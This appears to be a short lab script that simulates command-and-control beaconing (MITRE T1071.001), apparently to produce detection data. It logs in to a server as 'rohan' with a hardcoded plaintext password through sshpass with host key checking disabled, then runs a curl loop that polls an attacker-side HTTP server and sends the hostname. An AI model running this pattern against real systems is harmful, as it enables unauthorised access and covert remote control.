# Attack 3: Remote control (T1071.001)
# Signs in with Rohan's password and leaves a program behind that asks this computer for orders
# every few seconds, as a botnet does. Here it is only a loop with curl, and it throws the
# orders away.
cd /tmp && echo "nothing to do" > orders.txt
python3 -m http.server 8000 > /dev/null 2>&1 &
sleep 1
set -x
sshpass -p 'Winter@2026' ssh -o StrictHostKeyChecking=no -o LogLevel=ERROR rohan@server 'for i in $(seq 25); do curl -s "http://10.20.0.30:8000/orders.txt?from=$(hostname)" > /dev/null; sleep 5; done'
{ set +x; } 2> /dev/null
kill %1
